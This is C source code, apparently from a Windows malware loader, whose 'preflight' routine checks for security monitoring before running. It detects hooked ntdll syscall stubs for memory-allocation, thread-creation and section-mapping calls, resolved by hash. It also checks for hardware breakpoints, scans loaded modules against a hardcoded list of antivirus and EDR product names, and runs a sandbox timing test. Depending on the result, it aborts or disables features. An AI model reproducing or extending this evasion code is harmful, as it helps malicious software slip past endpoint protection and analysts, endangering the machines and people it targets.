
#include "preflight.h"

#ifdef dbg_on
#define dbg(m) ss_dbg(m)
#else
#define dbg(m) ((void)0)
#endif

#ifdef preflight

#ifndef preflight_action
#define preflight_action 0
#endif
#endif

int g_apt_disable_optional = 0;

int ss_stub_len(void* g) {
    const unsigned char* b = (const unsigned char*)g;
    int i;
    if (!b)
        return 0;
    if (b[0] != 0x4C || b[1] != 0x8B || b[2] != 0xD1 || b[3] != 0xB8)
        return 0;
    for (i = 8; i <= 29; i++)
        if (b[i] == 0x0F && b[i + 1] == 0x05 && b[i + 2] == 0xC3)
            return i + 3;
    return 0;
}

int ss_stub_is_pristine(void* fn) {
    return ss_stub_len(fn) != 0;
}

#ifdef preflight

extern const unsigned int g_h_ntallocatevirtualmemory;
extern const unsigned int g_h_ntprotectvirtualmemory;
extern const unsigned int g_h_ntcreatethreadex;
extern const unsigned int g_h_ntfreevirtualmemory;
extern const unsigned int g_h_ntcreatefile;
extern const unsigned int g_h_ntreadfile;
extern const unsigned int g_h_ntcreatesection;
extern const unsigned int g_h_ntmapviewofsection;

extern const unsigned int g_h_getthreadcontext;

#ifdef dbg_on

static void pf_dbg_cnt(const char* tag, unsigned int n) {
    static const char hx[] = "0123456789abcdef";
    char buf[64];
    int i = 0;
    int j;
    while (*tag && i < 40)
        buf[i++] = *tag++;
    buf[i++] = '0';
    buf[i++] = 'x';
    for (j = 28; j >= 0; j -= 4)
        buf[i++] = hx[(n >> j) & 0xF];
    buf[i] = 0;
    ss_dbg(buf);
}
#define PFDBG(m) ss_dbg(m)
#define PFDBGC(t, n) pf_dbg_cnt(t, (unsigned int)(n))
#else
#define PFDBG(m) ((void)0)
#define PFDBGC(t, n) ((void)0)
#endif

static int pf_patched_count(ctx_t* ctx, int* pristine) {
    unsigned int hs[8];
    int n = 0;
    int ok = 0;
    int k;

    *pristine = 0;
    if (!ctx->ntdll)
        return 0;
    hs[0] = g_h_ntallocatevirtualmemory;
    hs[1] = g_h_ntprotectvirtualmemory;
    hs[2] = g_h_ntcreatethreadex;
    hs[3] = g_h_ntfreevirtualmemory;
    hs[4] = g_h_ntcreatefile;
    hs[5] = g_h_ntreadfile;
    hs[6] = g_h_ntcreatesection;
    hs[7] = g_h_ntmapviewofsection;
    for (k = 0; k < 8; k++) {
        void* live = ss_export_by_hash(ctx, ctx->ntdll, hs[k]);
        if (!live)
            continue;
        if (ss_stub_is_pristine(live))
            ok++;
        else
            n++;
    }
    *pristine = ok;
    return n;
}

typedef BOOL(WINAPI* pf_getthreadcontext_t)(HANDLE, LPCONTEXT);

static int pf_check_hwbp(ctx_t* ctx) {
    pf_getthreadcontext_t gtc;
    CONTEXT c;
    unsigned char* raw = (unsigned char*)&c;
    PVOID base;
    size_t i;

    base = ctx->kernelbase ? ctx->kernelbase : ctx->kernel32;
    if (!base) {
        PFDBG("pf_hwbp_skip");
        return 0;
    }
    gtc = (pf_getthreadcontext_t)ss_export_by_hash(ctx, base, g_h_getthreadcontext);
    if (!gtc) {
        PFDBG("pf_hwbp_skip");
        return 0;
    }

    for (i = 0; i < sizeof(c); i++)
        raw[i] = 0;
    c.ContextFlags = 0x00100000;
    if (!gtc((HANDLE)(LONG_PTR)-2 , &c)) {
        PFDBG("pf_hwbp_skip");
        return 0;
    }
    if (c.Dr0 || c.Dr1 || c.Dr2 || c.Dr3 || (c.Dr7 & 0x55)) {

        PFDBG("pf_hwbp");
        return 1;
    }
    return 0;
}

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
} PF_UNICODE_STRING;

typedef struct {
    PVOID Flink;
    PVOID Blink;
} PF_LIST_ENTRY;

typedef struct {
    PF_LIST_ENTRY InLoadOrderLinks;
    PF_LIST_ENTRY InMemoryOrderLinks;
    PF_LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    PF_UNICODE_STRING FullDllName;
    PF_UNICODE_STRING BaseDllName;
} PF_LDR_ENTRY;

typedef struct {
    ULONG Length;
    BOOLEAN Initialized;
    PVOID SsHandle;
    PF_LIST_ENTRY InLoadOrderModuleList;
    PF_LIST_ENTRY InMemoryOrderModuleList;
    PF_LIST_ENTRY InInitializationOrderModuleList;
} PF_PEB_LDR_DATA;

typedef struct {
    BYTE InheritedAddressSpace;
    BYTE ReadImageFileExecOptions;
    BYTE BeingDebugged;
    BYTE BitField;
    PVOID Mutant;
    PVOID ImageBaseAddress;
    PF_PEB_LDR_DATA* Ldr;
} PF_PEB;

static PF_PEB* pf_peb(void) {
    unsigned long long p;

    asm("movq %%gs:0x60, %0" : "=r"(p));
    return (PF_PEB*)p;
}

static const char* const PF_TOKENS[] = {
    "crowd", "senso", "sophos", "csagent", "msmpeng", "nissub",
    "wlac", "velvet", "360", "qihoo", "trend", "mcafee", "eset", "kaspersky",
    "avp", "sentinel"
};
static const char* const PF_WEAK_TOKENS[] = { "amsi" };
#define PF_N_TOKENS ((int)(sizeof(PF_TOKENS) / sizeof(PF_TOKENS[0])))
#define PF_N_WEAK ((int)(sizeof(PF_WEAK_TOKENS) / sizeof(PF_WEAK_TOKENS[0])))

#define PF_NAME_CAP 64

static int pf_contains(const char* hay, const char* needle) {
    int i, j;
    for (i = 0; hay[i]; i++) {
        for (j = 0; needle[j]; j++)
            if (hay[i + j] != needle[j])
                break;
        if (!needle[j])
            return 1;
    }
    return 0;
}

static int pf_check_avmod(void) {
    PF_PEB* peb = pf_peb();
    PF_LIST_ENTRY* head;
    PF_LIST_ENTRY* ent;
    int guard = 0;
    int walked = 0;
    int hit = 0;
    int weak_seen = 0;

    if (!peb || !peb->Ldr)
        return 0;
    head = &peb->Ldr->InLoadOrderModuleList;
    ent = head->Flink;
    while (ent != head && guard++ < 1024) {
        PF_LDR_ENTRY* ldr = (PF_LDR_ENTRY*)ent;
        char name[PF_NAME_CAP + 1];
        unsigned int nch, i;

        nch = ldr->BaseDllName.Length / sizeof(WCHAR);
        if (ldr->BaseDllName.Buffer && nch && nch <= PF_NAME_CAP) {
            for (i = 0; i < nch; i++) {
                unsigned int ch = (unsigned int)ldr->BaseDllName.Buffer[i];
                if (ch >= 'A' && ch <= 'Z')
                    ch += 0x20;
                name[i] = (char)ch;
            }
            name[nch] = 0;
            walked++;
            for (i = 0; i < (unsigned int)PF_N_TOKENS; i++) {
                if (pf_contains(name, PF_TOKENS[i])) {
                    hit = (int)i + 1;
                    break;
                }
            }
            if (!hit && !weak_seen) {
                for (i = 0; i < (unsigned int)PF_N_WEAK; i++) {
                    if (pf_contains(name, PF_WEAK_TOKENS[i])) {
                        weak_seen = (int)i + 1;
                        break;
                    }
                }
            }
        }
        if (hit)
            break;
        ent = ent->Flink;
    }

    PFDBGC("pf_modcnt", (unsigned int)walked);
    if (weak_seen) {
        PFDBG("pf_avmodw");
        PFDBGC("pf_avtokw", (unsigned int)weak_seen);
    }
    if (hit) {
        PFDBG("pf_avmod");
        PFDBGC("pf_avtok", (unsigned int)hit);
        return 1;
    }
    return 0;
}

static void pf_check_timing(ctx_t* ctx) {
    unsigned long long before, after;
    LARGE_INTEGER t;

    if (!ctx->NtDelayExecution) {
        PFDBG("pf_timing_skip");
        return;
    }
    before = __builtin_ia32_rdtsc();
    t.QuadPart = -500000LL;
    ctx->NtDelayExecution(FALSE, &t);
    after = __builtin_ia32_rdtsc();
    if (after < before) {
        PFDBG("pf_timing_skip");
        return;
    }
    if (after - before < 20000000ULL || after - before > 2000000000ULL)
        PFDBG("pf_timing");
}

#endif

int ss_preflight(ctx_t* ctx) {
#ifdef preflight
    int patched = 0;
    int pristine = 0;
    int hwbp = 0;
    int avmod = 0;

    if (!ctx)
        return 0;

    patched = pf_patched_count(ctx, &pristine);
    PFDBGC("pf_stubok", (unsigned int)pristine);
    if (patched) {
        PFDBGC("pf_stubcnt", (unsigned int)patched);
        PFDBG("pf_patched");
    }
    hwbp = pf_check_hwbp(ctx);
    avmod = pf_check_avmod();
    pf_check_timing(ctx);

    if (!patched && !hwbp && !avmod)
        PFDBG("pf_clean");

#if preflight_action == 2
    if (patched || avmod)
        return 1;
#elif preflight_action == 1
    if (patched || avmod)
        g_apt_disable_optional = 1;
#endif
    return 0;
#else
    (void)ctx;
    return 0;
#endif
}
